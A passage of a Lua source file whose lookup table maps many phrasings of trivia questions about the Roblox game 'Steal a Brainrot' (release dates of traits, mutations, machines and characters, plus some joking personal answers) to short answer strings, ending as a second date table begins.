    ["when summer fuse machine released"] = "may2026",
    ["when summer fuse released"] = "may2026",
    ["when taco block released"] = "september2025",
    ["when taco blocks released"] = "november2025",
    ["when taco lucky block released"] = "september2025",
    ["when taco merchant npc released"] = "august2026",
    ["when taco merchant released"] = "august2026",
    ["when taco shop released"] = "august2026",
    ["when taco trait released"] = "june2025",
    ["when taco tuesday lucky block released"] = "september2025",
    ["when taco tuesday trait released"] = "june2025",
    ["when the best visual mutation for meowl released"] = "april2026",
    ["when the best visual mutation on meowl released"] = "april2026",
    ["when the most op brainrot added recently released"] = "august2026",
    ["when the most op brainrot added released"] = "august2026",
    ["when the most op brainrot recently released"] = "august2026",
    ["when the most op brainrot released"] = "august2026",
    ["when the most op brainrot released recently released"] = "august2026",
    ["when the most op brainrot that was added recently released"] = "august2026",
    ["when the most op brainrot that was added released"] = "august2026",
    ["when the most op brainrot that was released recently released"] = "august2026",
    ["when the op brainrot added recently released"] = "august2026",
    ["when the op brainrot added released"] = "august2026",
    ["when the op brainrot released"] = "august2026",
    ["when the op brainrot that was added recently released"] = "august2026",
    ["when the op brainrot that was added released"] = "august2026",
    ["when third fuse machine released"] = "december2025",
    ["when third fuse released"] = "december2025",
    ["when tombstone trait released"] = "october2025",
    ["when trade machine released"] = "february2026",
    ["when trade plaza released"] = "june2026",
    ["when trading machine released"] = "june2026",
    ["when trait incubator released"] = "april2026",
    ["when tung tung attack released"] = "june2025",
    ["when tung tung released"] = "june2025",
    ["when tung tung trait released"] = "june2025",
    ["when tung tung zombie released"] = "june2025",
    ["when valentine fuse released"] = "february2026",
    ["when valentine machine released"] = "february2026",
    ["when valentine trait released"] = "february2026",
    ["when valentines machine released"] = "february2026",
    ["when visually best mutation for meowl released"] = "april2026",
    ["when visually best mutation on meowl released"] = "april2026",
    ["when was 1 year event trait released"] = "may2026",
    ["when was 1 year trait released"] = "may2026",
    ["when was 10 billion trait released"] = "june2025",
    ["when was 10 billion visits trait released"] = "june2025",
    ["when was 10b trait released"] = "june2025",
    ["when was 1st craft machine released"] = "september2025",
    ["when was 1st craft released"] = "september2025",
    ["when was 1st fuse machine released"] = "august2025",
    ["when was 1st fuse released"] = "august2025",
    ["when was 1st lucky block released"] = "july2025",
    ["when was 1st machine added released"] = "june2025",
    ["when was 1st machine released"] = "june2025",
    ["when was 2026 trait released"] = "december2025",
    ["when was 26 trait released"] = "december2025",
    ["when was 2nd fuse machine released"] = "october2025",
    ["when was 2nd fuse released"] = "october2025",
    ["when was 3rd fuse machine released"] = "december2025",
    ["when was 3rd fuse released"] = "december2025",
    ["when was 4th fuse machine released"] = "march2026",
    ["when was 4th fuse released"] = "march2026",
    ["when was 4th of july trait released"] = "july2025",
    ["when was 5th fuse machine released"] = "may2026",
    ["when was 5th fuse released"] = "may2026",
    ["when was admin machine released"] = "november2025",
    ["when was anniversary trait released"] = "may2026",
    ["when was asteroid trait released"] = "june2025",
    ["when was bee block released"] = "august2026",
    ["when was bee lucky block brainrot released"] = "august2026",
    ["when was bee lucky block in sab released"] = "august2026",
    ["when was bee lucky block in the game released"] = "august2026",
    ["when was bee lucky block released"] = "august2026",
    ["when was bee lucky blocks released"] = "august2026",
    ["when was bee lucky released"] = "august2026",
    ["when was bee shop brainrot released"] = "august2026",
    ["when was bee update brainrot released"] = "august2026",
    ["when was best bee brainrot released"] = "august2026",
    ["when was best bee lucky block brainrot released"] = "august2026",
    ["when was best bee shop brainrot released"] = "august2026",
    ["when was best brainrot added last saturday released"] = "august2026",
    ["when was best brainrot added last week released"] = "august2026",
    ["when was best brainrot from bee lucky block released"] = "august2026",
    ["when was best brainrot in bee lucky block released"] = "august2026",
    ["when was best brainrot released last saturday released"] = "august2026",
    ["when was best brainrot released last week released"] = "august2026",
    ["when was best brainrot that was added last saturday released"] = "august2026",
    ["when was best brainrot that was added last week released"] = "august2026",
    ["when was best brainrot that was released last saturday released"] = "august2026",
    ["when was best brainrot that was released last week released"] = "august2026",
    ["when was best looking mutation for meowl released"] = "april2026",
    ["when was best looking mutation on meowl released"] = "april2026",
    ["when was best mutation for meowl visually released"] = "april2026",
    ["when was best visual mutation for favorite brainrot released"] = "april2026",
    ["when was best visual mutation for meowl released"] = "april2026",
    ["when was best visual mutation for my favorite brainrot released"] = "april2026",
    ["when was best visual mutation on meowl released"] = "april2026",
    ["when was bloodrot mutation released"] = "june2025",
    ["when was bloodrot released"] = "june2025",
    ["when was blue egg trait released"] = "april2026",
    ["when was bombardiro trait released"] = "june2025",
    ["when was brainrot added last saturday released"] = "august2026",
    ["when was brainrot added last week released"] = "august2026",
    ["when was brainrot god lucky block released"] = "july2025",
    ["when was brainrot released last saturday released"] = "august2026",
    ["when was brainrot released last week released"] = "august2026",
    ["when was brainrot that was added last saturday released"] = "august2026",
    ["when was brainrot that was added last week released"] = "august2026",
    ["when was brainrot that was released last saturday released"] = "august2026",
    ["when was brainrot that was released last week released"] = "august2026",
    ["when was bruno mars concert trait released"] = "january2026",
    ["when was bruno mars trait released"] = "january2026",
    ["when was bubblegum machine released"] = "july2025",
    ["when was bubblegum trait released"] = "july2025",
    ["when was bull trait released"] = "july2026",
    ["when was bunny ears released"] = "april2026",
    ["when was bunny ears trait released"] = "april2026",
    ["when was candy mutation released"] = "july2025",
    ["when was chipso and queso released"] = "october2025",
    ["when was chipso queso released"] = "october2025",
    ["when was chipso released"] = "october2025",
    ["when was chocolate trait released"] = "february2026",
    ["when was comet struck released"] = "june2025",
    ["when was comet struck trait released"] = "june2025",
    ["when was concert trait released"] = "january2026",
    ["when was crab rave released"] = "june2025",
    ["when was crab rave trait released"] = "june2025",
    ["when was craft machine released"] = "september2025",
    ["when was craft released"] = "september2025",
    ["when was crystal mutation released"] = "july2026",
    ["when was cupid fuse released"] = "february2026",
    ["when was cupid machine released"] = "february2026",
    ["when was current fuse released"] = "june2025",
    ["when was cursed mutation released"] = "january2026",
    ["when was cursed released"] = "january2026",
    ["when was cyber admin machine released"] = "april2026",
    ["when was cyber admin released"] = "april2026",
    ["when was cyber craft machine released"] = "april2026",
    ["when was cyber craft released"] = "april2026",
    ["when was cyber mutation released"] = "april2026",
    ["when was cyber released"] = "april2026",
    ["when was cybercraft released"] = "april2026",
    ["when was divine admin machine released"] = "february2026",
    ["when was divine admin released"] = "february2026",
    ["when was divine fuse machine released"] = "march2026",
    ["when was divine fuse released"] = "march2026",
    ["when was divine halo trait released"] = "february2026",
    ["when was divine mutation released"] = "february2026",
    ["when was duels machine released"] = "january2026",
    ["when was duels released"] = "january2026",
    ["when was duels update released"] = "january2026",
    ["when was egg incubator released"] = "april2026",
    ["when was egg trait incubator released"] = "april2026",
    ["when was extinct event trait released"] = "september2025",
    ["when was extinct trait released"] = "september2025",
    ["when was fat sammy npc released"] = "august2025",
    ["when was fat sammy released"] = "august2025",
    ["when was fav mutation released"] = "august2025",
    ["when was favorite mutation released"] = "august2025",
    ["when was favourite mutation released"] = "august2025",
    ["when was fifth fuse machine released"] = "may2026",
    ["when was fifth fuse released"] = "may2026",
    ["when was fire trait released"] = "june2025",
    ["when was firework trait released"] = "july2025",
    ["when was first craft machine released"] = "september2025",
    ["when was first craft released"] = "september2025",
    ["when was first fuse machine released"] = "august2025",
    ["when was first fuse released"] = "august2025",
    ["when was first lucky block released"] = "july2025",
    ["when was first machine added released"] = "june2025",
    ["when was first machine added to sab released"] = "june2025",
    ["when was first machine added to the game released"] = "june2025",
    ["when was first machine in game released"] = "june2025",
    ["when was first machine in sab released"] = "june2025",
    ["when was first machine in the game released"] = "june2025",
    ["when was first machine released"] = "june2025",
    ["when was fourth fuse machine released"] = "march2026",
    ["when was fourth fuse released"] = "march2026",
    ["when was fuse machine original released"] = "august2025",
    ["when was fuse machine released"] = "august2025",
    ["when was fuse machine return released"] = "january2026",
    ["when was fuse released"] = "august2025",
    ["when was fuse return released"] = "january2026",
    ["when was galaxy mutation released"] = "august2025",
    ["when was galaxy released"] = "august2025",
    ["when was game created released"] = "may2025",
    ["when was game launched released"] = "may2025",
    ["when was game made released"] = "may2025",
    ["when was game release released"] = "may2025",
    ["when was game released released"] = "may2025",
    ["when was glitch trait released"] = "june2025",
    ["when was glitched trait released"] = "june2025",
    ["when was granny trait released"] = "march2026",
    ["when was green egg trait released"] = "april2026",
    ["when was halo trait released"] = "february2026",
    ["when was headless horseman released"] = "february2026",
    ["when was headlesshorseman released"] = "february2026",
    ["when was incubator machine released"] = "april2026",
    ["when was indonesia trait released"] = "june2025",
    ["when was jack o lantern trait released"] = "october2025",
    ["when was jackolantern trait released"] = "october2025",
    ["when was john pork released"] = "may2026",
    ["when was johnpork released"] = "may2026",
    ["when was last craft machine released"] = "april2026",
    ["when was last craft released"] = "april2026",
    ["when was last fuse machine released"] = "june2025",
    ["when was last fuse released"] = "june2025",
    ["when was latest craft machine released"] = "april2026",
    ["when was latest craft released"] = "april2026",
    ["when was latest fuse machine released"] = "june2025",
    ["when was latest fuse released"] = "june2025",
    ["when was lava mutation released"] = "july2025",
    ["when was los taco block released"] = "november2025",
    ["when was los taco blocks released"] = "november2025",
    ["when was los trader released"] = "june2026",
    ["when was los traders released"] = "june2026",
    ["when was lucky block released"] = "july2025",
    ["when was lucky blocks released"] = "july2025",
    ["when was lucky pot trait released"] = "january2026",
    ["when was lucky trait released"] = "january2026",
    ["when was meowl released"] = "october2025",
    ["when was molten mutation released"] = "july2025",
    ["when was most op bee lucky block brainrot released"] = "august2026",
    ["when was most op brainrot added recently released"] = "august2026",
    ["when was most op brainrot added released"] = "august2026",
    ["when was most op brainrot from bee lucky block released"] = "august2026",
    ["when was most op brainrot in bee lucky block released"] = "august2026",
    ["when was most op brainrot recently released"] = "august2026",
    ["when was most op brainrot released"] = "august2026",
    ["when was most op brainrot released recently released"] = "august2026",
    ["when was most op brainrot released released"] = "august2026",
    ["when was most op brainrot that was added recently released"] = "august2026",
    ["when was most op brainrot that was added released"] = "august2026",
    ["when was most op brainrot that was released recently released"] = "august2026",
    ["when was most op brainrot that was released released"] = "august2026",
    ["when was my fav mutation released"] = "august2025",
    ["when was my favorite mutation released"] = "august2025",
    ["when was my favorite visual mutation for meowl released"] = "april2026",
    ["when was my favourite mutation released"] = "august2025",
    ["when was my favourite visual mutation for meowl released"] = "april2026",
    ["when was mythic lucky block released"] = "july2025",
    ["when was new year 2026 trait released"] = "december2025",
    ["when was new year fuse released"] = "december2025",
    ["when was new year machine released"] = "december2025",
    ["when was new years machine released"] = "december2025",
    ["when was newest craft machine released"] = "april2026",
    ["when was newest craft released"] = "april2026",
    ["when was newest fuse machine released"] = "june2025",
    ["when was newest fuse released"] = "june2025",
    ["when was nyan cat released"] = "june2025",
    ["when was nyan cat trait released"] = "june2025",
    ["when was nyan trait released"] = "june2025",
    ["when was nyancat released"] = "june2025",
    ["when was og fuse machine released"] = "january2026",
    ["when was oldest fuse released"] = "august2025",
    ["when was oldest machine released"] = "june2025",
    ["when was op brainrot added recently released"] = "august2026",
    ["when was op brainrot added released"] = "august2026",
    ["when was op brainrot recently released"] = "august2026",
    ["when was op brainrot released"] = "august2026",
    ["when was op brainrot released recently released"] = "august2026",
    ["when was op brainrot that was added recently released"] = "august2026",
    ["when was op brainrot that was added released"] = "august2026",
    ["when was op brainrot that was released recently released"] = "august2026",
    ["when was orange egg trait released"] = "orangeegg",
    ["when was orchideon released"] = "august2026",
    ["when was orchidox released"] = "august2026",
    ["when was original craft machine released"] = "september2025",
    ["when was original fuse machine released"] = "august2025",
    ["when was original fuse released"] = "august2025",
    ["when was original lucky block released"] = "july2025",
    ["when was original machine released"] = "june2025",
    ["when was overall fav mutation released"] = "august2025",
    ["when was overall favorite mutation released"] = "august2025",
    ["when was overall favourite mutation released"] = "august2025",
    ["when was phantom mutation released"] = "june2026",
    ["when was pink egg trait released"] = "april2026",
    ["when was queso released"] = "october2025",
    ["when was radioactive mutation released"] = "november2025",
    ["when was radioactive released"] = "november2025",
    ["when was rain trait released"] = "june2025",
    ["when was rain weather trait released"] = "june2025",
    ["when was rainbow fuse machine released"] = "june2025",
    ["when was rainbow fuse released"] = "june2025",
    ["when was rainbow machine released"] = "june2025",
    ["when was rainbowfuse released"] = "june2025",
    ["when was rainbowmachine released"] = "june2025",
    ["when was recent fuse released"] = "june2025",
    ["when was reindeer trait released"] = "december2025",
    ["when was revived fuse machine released"] = "january2026",
    ["when was rip tombstone released"] = "october2025",
    ["when was rip tombstone trait released"] = "october2025",
    ["when was rng machine released"] = "august2026",
    ["when was sab created released"] = "may2025",
    ["when was sab game release released"] = "may2025",
    ["when was sab launched released"] = "may2025",
    ["when was sab made released"] = "may2025",
    ["when was sab release released"] = "may2025",
    ["when was sab released released"] = "may2025",
    ["when was sammy fav mutation released"] = "august2025",
    ["when was sammy favorite mutation released"] = "august2025",
    ["when was sammy favorite visual mutation for meowl released"] = "april2026",
    ["when was sammy favourite mutation released"] = "august2025",
    ["when was sammys favorite mutation released"] = "august2025",
    ["when was sammys favorite visual mutation for meowl released"] = "april2026",
    ["when was sammys favourite mutation released"] = "august2025",
    ["when was santa fuse released"] = "december2025",
    ["when was santa hat trait released"] = "december2025",
    ["when was santa machine released"] = "december2025",
    ["when was santahat trait released"] = "december2025",
    ["when was santas fuse machine released"] = "december2025",
    ["when was santas fuse released"] = "december2025",
    ["when was second fuse machine released"] = "october2025",
    ["when was second fuse released"] = "october2025",
    ["when was secret lucky block released"] = "july2025",
    ["when was shark trait released"] = "june2025",
    ["when was skeleton trait released"] = "september2025",
    ["when was skibidi toilet released"] = "december2025",
    ["when was skibidi trait released"] = "june2025",
    ["when was skibiditoilet released"] = "december2025",
    ["when was snow trait released"] = "june2025",
    ["when was snow weather trait released"] = "june2025",
    ["when was snowy trait released"] = "june2025",
    ["when was solar flare trait released"] = "june2025",
    ["when was spain event trait released"] = "july2026",
    ["when was spain trait released"] = "july2026",
    ["when was spyder elephant released"] = "may2026",
    ["when was spyderelephant released"] = "may2026",
    ["when was starfall trait released"] = "june2025",
    ["when was starfall weather trait released"] = "june2025",
    ["when was steal a brainrot created released"] = "may2025",
    ["when was steal a brainrot game released"] = "may2025",
    ["when was steal a brainrot launched released"] = "may2025",
    ["when was steal a brainrot made released"] = "may2025",
    ["when was steal a brainrot release released"] = "may2025",
    ["when was steal a brainrot released released"] = "may2025",
    ["when was strawberry elephant released"] = "august2025",
    ["when was strawberryelephant released"] = "august2025",
    ["when was strongest brainrot added recently released"] = "august2026",
    ["when was strongest brainrot added released"] = "august2026",
    ["when was strongest brainrot recently released"] = "august2026",
    ["when was strongest brainrot released recently released"] = "august2026",
    ["when was strongest brainrot that was added recently released"] = "august2026",
    ["when was strongest brainrot that was added released"] = "august2026",
    ["when was strongest brainrot that was released recently released"] = "august2026",
    ["when was summer fuse machine released"] = "may2026",
    ["when was summer fuse released"] = "may2026",
    ["when was taco block released"] = "september2025",
    ["when was taco blocks released"] = "november2025",
    ["when was taco lucky block released"] = "september2025",
    ["when was taco merchant npc released"] = "august2026",
    ["when was taco merchant released"] = "august2026",
    ["when was taco shop released"] = "august2026",
    ["when was taco trait released"] = "june2025",
    ["when was taco tuesday lucky block released"] = "september2025",
    ["when was taco tuesday trait released"] = "june2025",
    ["when was the bee lucky block released"] = "august2026",
    ["when was the best visual mutation for meowl released"] = "april2026",
    ["when was the best visual mutation on meowl released"] = "april2026",
    ["when was the headless horseman released"] = "february2026",
    ["when was the john pork released"] = "may2026",
    ["when was the meowl released"] = "october2025",
    ["when was the most op brainrot added recently released"] = "august2026",
    ["when was the most op brainrot added released"] = "august2026",
    ["when was the most op brainrot recently released"] = "august2026",
    ["when was the most op brainrot released"] = "august2026",
    ["when was the most op brainrot released recently released"] = "august2026",
    ["when was the most op brainrot that was added recently released"] = "august2026",
    ["when was the most op brainrot that was added released"] = "august2026",
    ["when was the most op brainrot that was released recently released"] = "august2026",
    ["when was the op brainrot added recently released"] = "august2026",
    ["when was the op brainrot added released"] = "august2026",
    ["when was the op brainrot released"] = "august2026",
    ["when was the op brainrot that was added recently released"] = "august2026",
    ["when was the op brainrot that was added released"] = "august2026",
    ["when was the skibidi toilet released"] = "december2025",
    ["when was the spyder elephant released"] = "may2026",
    ["when was the strawberry elephant released"] = "august2025",
    ["when was third fuse machine released"] = "december2025",
    ["when was third fuse released"] = "december2025",
    ["when was tombstone trait released"] = "october2025",
    ["when was trade machine released"] = "february2026",
    ["when was trade plaza released"] = "june2026",
    ["when was trading machine released"] = "june2026",
    ["when was trait incubator released"] = "april2026",
    ["when was tung tung attack released"] = "june2025",
    ["when was tung tung released"] = "june2025",
    ["when was tung tung trait released"] = "june2025",
    ["when was tung tung zombie released"] = "june2025",
    ["when was valentine fuse released"] = "february2026",
    ["when was valentine machine released"] = "february2026",
    ["when was valentine trait released"] = "february2026",
    ["when was valentines machine released"] = "february2026",
    ["when was visually best mutation for meowl released"] = "april2026",
    ["when was visually best mutation on meowl released"] = "april2026",
    ["when was witch fuse machine released"] = "october2025",
    ["when was witch fuse released"] = "october2025",
    ["when was witch machine released"] = "october2025",
    ["when was witch released"] = "october2025",
    ["when was witching hour released"] = "october2025",
    ["when was witching hour trait released"] = "october2025",
    ["when was yin yang mutation released"] = "september2025",
    ["when was yin yang released"] = "september2025",
    ["when was yinyang mutation released"] = "september2025",
    ["when was yinyang released"] = "september2025",
    ["when was zombie trait released"] = "june2025",
    ["when witch fuse machine released"] = "october2025",
    ["when witch fuse released"] = "october2025",
    ["when witch machine released"] = "october2025",
    ["when witch released"] = "october2025",
    ["when witching hour released"] = "october2025",
    ["when witching hour trait released"] = "october2025",
    ["when yin yang mutation released"] = "september2025",
    ["when yin yang released"] = "september2025",
    ["when yinyang mutation released"] = "september2025",
    ["when yinyang released"] = "september2025",
    ["when zombie trait released"] = "june2025",
    ["where can you get draculino"] = "caveisland",
    ["where can you obtain draculino"] = "caveisland",
    ["where do you get draculino"] = "caveisland",
    ["where go"] = "gym",
    ["where i go"] = "gym",
    ["where is draculino from"] = "caveisland",
    ["where is draculino obtained from"] = "caveisland",
    ["where live"] = "usa",
    ["which 3 brainrots got reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["which 3 brainrots were reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["which brainrot got deleted"] = "tungtungtungsahur",
    ["which brainrot got remove"] = "tungtungtungsahur",
    ["which brainrot got removed"] = "tungtungtungsahur",
    ["which brainrot got reworked"] = "sammynispyderini",
    ["which brainrot was added in todays admin abuse"] = "lupaandlipa",
    ["which brainrot was added in todays update"] = "hydraserpent",
    ["which brainrot was added last saturday"] = "orchidox",
    ["which brainrot was added last week"] = "orchidox",
    ["which brainrot was added today"] = "hydraserpent",
    ["which brainrot was deleted"] = "tungtungtungsahur",
    ["which brainrot was released last saturday"] = "orchidox",
    ["which brainrot was released last week"] = "orchidox",
    ["which brainrot was removed"] = "tungtungtungsahur",
    ["which brainrot was reworked"] = "sammynispyderini",
    ["which brainrots got deleted"] = "tungtungtungsahurcrocidilopenisini",
    ["which brainrots got remove"] = "tungtungtungsahurcrocidilopenisini",
    ["which brainrots got removed"] = "tungtungtungsahurcrocidilopenisini",
    ["which brainrots got reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["which brainrots were deleted"] = "tungtungtungsahurcrocidilopenisini",
    ["which brainrots were removed"] = "tungtungtungsahurcrocidilopenisini",
    ["which brainrots were reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["which egg can you get dragon cannelloni from"] = "dragonegg",
    ["which egg can you obtain dragon cannelloni from"] = "dragonegg",
    ["which egg is dragon cannelloni from"] = "dragonegg",
    ["which island is draculino from"] = "caveisland",
    ["which mutation looks best on meowl"] = "cyber",
    ["which mutation looks the best on meowl"] = "cyber",
    ["which snake brainrot is in the game"] = "hydraserpent",
    ["which snake brainrot was added"] = "hydraserpent",
    ["which snake brainrot was added in todays update"] = "hydraserpent",
    ["which snake brainrot was added today"] = "hydraserpent",
    ["white"] = "white",
    ["who do i hate"] = "secretlokii",
    ["who do i hate most"] = "secretlokii",
    ["who do i hate the most"] = "secretlokii",
    ["who does sammy hate"] = "secretlokii",
    ["who does sammy hate most"] = "secretlokii",
    ["who does sammy hate the most"] = "secretlokii",
    ["who hate"] = "secretlokii",
    ["who hate most"] = "secretlokii",
    ["who hates"] = "secretlokii",
    ["who hates most"] = "secretlokii",
    ["who host admin abuse"] = "jandel",
    ["who hosted admin abuse"] = "jandel",
    ["who is a competitive player at valorant"] = "sammy",
    ["who is a competitive valorant player"] = "sammy",
    ["who is better than loki"] = "jandel",
    ["who is better than lokii"] = "jandel",
    ["who is better than luckymatg"] = "jandel",
    ["who is better than secretloki"] = "jandel",
    ["who is better than secretlokii"] = "jandel",
    ["who is competitive player at valorant"] = "sammy",
    ["who is my friend that is a youtuber that has food in his name"] = "steak",
    ["who is my friend that is a youtuber that has food in name"] = "steak",
    ["who is my friend that is a youtuber with food"] = "steak",
    ["who is my friend that is a youtuber with food in his name"] = "steak",
    ["who is my friend that is a youtuber with food in name"] = "steak",
    ["who is my friend youtuber that has food in his name"] = "steak",
    ["who is my friend youtuber with food in his name"] = "steak",
    ["who is my least favorite person"] = "secretlokii",
    ["who is my least favourite person"] = "secretlokii",
    ["who is my youtuber friend that has food in his name"] = "steak",
    ["who is my youtuber friend that has food in name"] = "steak",
    ["who is my youtuber friend with food"] = "steak",
    ["who is my youtuber friend with food in his name"] = "steak",
    ["who is my youtuber friend with food in name"] = "steak",
    ["who is sammy least favorite person"] = "secretlokii",
    ["who is sammy least favourite person"] = "secretlokii",
    ["who is sammys least favorite person"] = "secretlokii",
    ["who is sammys least favourite person"] = "secretlokii",
    ["who is the person better than loki"] = "jandel",
    ["who is the person better than lokii"] = "jandel",
    ["who is the person better than luckymatg"] = "jandel",
    ["who is the person better than secretloki"] = "jandel",
    ["who is the person better than secretlokii"] = "jandel",
    ["who is the person worse than jandel"] = "secretlokii",
    ["who is the person worser than jandel"] = "secretlokii",
    ["who is the worst person"] = "secretlokii",
    ["who is the youtuber friend with food in his name"] = "steak",
    ["who is the youtuber that has food in his name"] = "steak",
    ["who is the youtuber with food in his name"] = "steak",
    ["who is worse than jandel"] = "secretlokii",
    ["who is worser than jandel"] = "secretlokii",
    ["who is worst person"] = "secretlokii",
    ["who plays competitive valorant"] = "sammy",
    ["who plays valorant competitively"] = "sammy",
    ["winterhour"] = "winterhour",
    ["witch"] = "witchfuse",
    ["witch date"] = "october2025",
    ["witch day"] = "11",
    ["witch fuse"] = "witchfuse",
    ["witch fuse date"] = "october2025",
    ["witch fuse day"] = "11",
    ["witch fuse machine"] = "witchfuse",
    ["witch fuse machine date"] = "october2025",
    ["witch fuse machine day"] = "11",
    ["witch fuse machine month"] = "october",
    ["witch fuse machine release"] = "october2025",
    ["witch fuse machine release date"] = "october2025",
    ["witch fuse machine release day"] = "11",
    ["witch fuse machine release month"] = "october",
    ["witch fuse machine release year"] = "2025",
    ["witch fuse machine year"] = "2025",
    ["witch fuse month"] = "october",
    ["witch fuse release"] = "october2025",
    ["witch fuse release date"] = "october2025",
    ["witch fuse release day"] = "11",
    ["witch fuse release month"] = "october",
    ["witch fuse release year"] = "2025",
    ["witch fuse year"] = "2025",
    ["witch machine"] = "witchfuse",
    ["witch machine date"] = "october2025",
    ["witch machine day"] = "11",
    ["witch machine month"] = "october",
    ["witch machine release"] = "october2025",
    ["witch machine release date"] = "october2025",
    ["witch machine release day"] = "11",
    ["witch machine release month"] = "october",
    ["witch machine release year"] = "2025",
    ["witch machine year"] = "2025",
    ["witch month"] = "october",
    ["witch release"] = "october2025",
    ["witch release date"] = "october2025",
    ["witch release day"] = "11",
    ["witch release month"] = "october",
    ["witch release year"] = "2025",
    ["witch year"] = "2025",
    ["witchfuse"] = "witchfuse",
    ["witching hour"] = "witchinghour",
    ["witching hour date"] = "october2025",
    ["witching hour month"] = "october",
    ["witching hour release"] = "october2025",
    ["witching hour release date"] = "october2025",
    ["witching hour release month"] = "october",
    ["witching hour release year"] = "2025",
    ["witching hour trait"] = "witchinghour",
    ["witching hour trait date"] = "october2025",
    ["witching hour trait month"] = "october",
    ["witching hour trait release"] = "october2025",
    ["witching hour trait release date"] = "october2025",
    ["witching hour trait release month"] = "october",
    ["witching hour trait release year"] = "2025",
    ["witching hour trait year"] = "2025",
    ["witching hour year"] = "2025",
    ["witchinghour"] = "witchinghour",
    ["worse garden"] = "1speedkeyboardescape",
    ["worse grow"] = "1speedkeyboardescape",
    ["worse jandel"] = "secretlokii",
    ["worse than grow a garden"] = "1speedkeyboardescape",
    ["worse than growagarden"] = "1speedkeyboardescape",
    ["worse than jandel"] = "secretlokii",
    ["worser garden"] = "1speedkeyboardescape",
    ["worser grow"] = "1speedkeyboardescape",
    ["worser jandel"] = "secretlokii",
    ["worser than grow a garden"] = "1speedkeyboardescape",
    ["worser than growagarden"] = "1speedkeyboardescape",
    ["worser than jandel"] = "secretlokii",
    ["worst"] = "banditoaxolito",
    ["worst brainrot"] = "banditoaxolito",
    ["worst enemy"] = "jandel",
    ["worst in game"] = "banditoaxolito",
    ["worst person"] = "secretlokii",
    ["worst person is secretlokii"] = "secretlokii",
    ["worst rng"] = "banditoaxolito",
    ["worst taco merchant"] = "burritobat",
    ["year began making games"] = "2013",
    ["year began making games release year"] = "2013",
    ["year began making games year"] = "2013",
    ["year born"] = "2002",
    ["year headless horseman"] = "2026",
    ["year i began making games"] = "2013",
    ["year i began making games in roblox"] = "2013",
    ["year i began making games in roblox release year"] = "2013",
    ["year i began making games in roblox year"] = "2013",
    ["year i began making games on roblox"] = "2013",
    ["year i began making games on roblox release year"] = "2013",
    ["year i began making games on roblox year"] = "2013",
    ["year i began making games release year"] = "2013",
    ["year i began making games year"] = "2013",
    ["year i started making games"] = "2013",
    ["year i started making games in roblox"] = "2013",
    ["year i started making games in roblox release year"] = "2013",
    ["year i started making games in roblox year"] = "2013",
    ["year i started making games on roblox"] = "2013",
    ["year i started making games on roblox release year"] = "2013",
    ["year i started making games on roblox year"] = "2013",
    ["year i started making games release year"] = "2013",
    ["year i started making games year"] = "2013",
    ["year john pork"] = "2026",
    ["year making games"] = "2013",
    ["year meowl"] = "2025",
    ["year sammy began making games"] = "2013",
    ["year sammy began making games on roblox"] = "2013",
    ["year sammy began making games on roblox release year"] = "2013",
    ["year sammy began making games on roblox year"] = "2013",
    ["year sammy began making games release year"] = "2013",
    ["year sammy began making games year"] = "2013",
    ["year sammy started making games"] = "2013",
    ["year sammy started making games on roblox"] = "2013",
    ["year sammy started making games on roblox release year"] = "2013",
    ["year sammy started making games on roblox year"] = "2013",
    ["year sammy started making games release year"] = "2013",
    ["year sammy started making games year"] = "2013",
    ["year skibidi toilet"] = "2025",
    ["year spyder elephant"] = "2026",
    ["year started making games"] = "2013",
    ["year started making games release year"] = "2013",
    ["year started making games year"] = "2013",
    ["year strawberry elephant"] = "2025",
    ["year when headless horseman released"] = "2026",
    ["year when john pork released"] = "2026",
    ["year when meowl released"] = "2025",
    ["year when skibidi toilet released"] = "2025",
    ["year when spyder elephant released"] = "2026",
    ["year when strawberry elephant released"] = "2025",
    ["yellow"] = "yellow",
    ["yin yang"] = "yinyang",
    ["yin yang date"] = "september2025",
    ["yin yang day"] = "27",
    ["yin yang month"] = "september",
    ["yin yang mutation"] = "yinyang",
    ["yin yang mutation date"] = "september2025",
    ["yin yang mutation day"] = "27",
    ["yin yang mutation month"] = "september",
    ["yin yang mutation release"] = "september2025",
    ["yin yang mutation release date"] = "september2025",
    ["yin yang mutation release day"] = "27",
    ["yin yang mutation release month"] = "september",
    ["yin yang mutation release year"] = "2025",
    ["yin yang mutation year"] = "2025",
    ["yin yang release"] = "september2025",
    ["yin yang release date"] = "september2025",
    ["yin yang release day"] = "27",
    ["yin yang release month"] = "september",
    ["yin yang release year"] = "2025",
    ["yin yang year"] = "2025",
    ["yinyang"] = "yinyang",
    ["yinyang date"] = "september2025",
    ["yinyang day"] = "27",
    ["yinyang month"] = "september",
    ["yinyang mutation"] = "yinyang",
    ["yinyang mutation date"] = "september2025",
    ["yinyang mutation day"] = "27",
    ["yinyang mutation month"] = "september",
    ["yinyang mutation release"] = "september2025",
    ["yinyang mutation release date"] = "september2025",
    ["yinyang mutation release day"] = "27",
    ["yinyang mutation release month"] = "september",
    ["yinyang mutation release year"] = "2025",
    ["yinyang mutation year"] = "2025",
    ["yinyang release"] = "september2025",
    ["yinyang release date"] = "september2025",
    ["yinyang release day"] = "27",
    ["yinyang release month"] = "september",
    ["yinyang release year"] = "2025",
    ["yinyang year"] = "2025",
    ["youtuber food"] = "steak",
    ["youtuber food in name"] = "steak",
    ["youtuber food name"] = "steak",
    ["youtuber friend food"] = "steak",
    ["youtuber friend that has food in his name"] = "steak",
    ["youtuber friend that has food in name"] = "steak",
    ["youtuber friend with food"] = "steak",
    ["youtuber friend with food in his name"] = "steak",
    ["youtuber friend with food in name"] = "steak",
    ["youtuber that has food in his name"] = "steak",
    ["youtuber with food"] = "steak",
    ["youtuber with food in his name"] = "steak",
    ["youtuber with food in name"] = "steak",
    ["zombie"] = "zombie",
    ["zombie trait"] = "tungtung",
    ["zombie trait date"] = "june2025",
    ["zombie trait month"] = "june",
    ["zombie trait release"] = "june2025",
    ["zombie trait release date"] = "june2025",
    ["zombie trait release month"] = "june",
    ["zombie trait release year"] = "2025",
    ["zombie trait year"] = "2025",
}
local RiddleDates = {
    ["1 year event trait"] = {date = "may2026", day = "", month = "may", year = "2026"},
    ["1 year trait"] = {date = "may2026", day = "", month = "may", year = "2026"},
    ["10 billion trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["10 billion visits trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
    ["10b trait"] = {date = "june2025", day = "", month = "june", year = "2025"},
